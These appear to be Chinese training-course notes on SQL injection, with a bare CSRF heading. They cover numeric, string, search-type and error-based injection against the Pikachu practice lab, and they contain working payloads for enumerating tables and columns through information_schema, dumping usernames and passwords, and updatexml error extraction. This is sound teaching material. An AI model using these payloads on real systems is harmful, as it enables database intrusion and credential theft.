# csrf，sql

天融信实训

# csrf客户端请求伪造

# sql

[Sql知识](https://www.yuque.com/threed33/titpx1/fy6epyq8hfk4ri3a "Sql知识")

## 数字型

找注入点

判断列数 order by

union 联合查询

数据库名 database()

```
group_concat(table_name) from information_schema.tables where table_schema=database()
```

```
group_concat(column_name) from information_schema.columns where table_schema=database() and table_name='admin'
```

查列内容和平常查表一样

```
group_concat(username,':',password) from pikachu.users#
```

## 字符型

与数字型注入不同的是，字符型注入所使用的sql语句往往形如：

```
select name from users where name='abc' and passwd='123'
```

判断一个位置是否为字符型注入时，需要使用特殊符号对输入的数据构造闭合

在name处输入：1'同时使用-- 、--+、#等注释标记进行注释

则传入数据库的sql语句则变成了如下：

```
select name from users where name='1' --+' and passwd='123'
```

闭合了name处的' 用--+注释第二个'及后面的内容，则可以在1'与--+之间插入代码

  

---

### 搜索型注入

本质上和字符型注入的方式基本一样但闭合的特殊符号换成了%，形如select xxx from xxx where xxx like '%abcd%'，这里是%'

### xx型注入

其他构造闭合的方式，如)，这里是')

## 报错注入

```
' or updatexml(1,concat(0x7e,substr((select group_concat(table_name) from information_schema.tables where table_schema=database()),32,31),0x7e),1) or '
```

```
' or
updatexml(1,concat(0x7e,substr((select group_concat(column_name) from information_schema.columns where table_name='users'),1,31),0x7e),1) or '
```

## 盲注
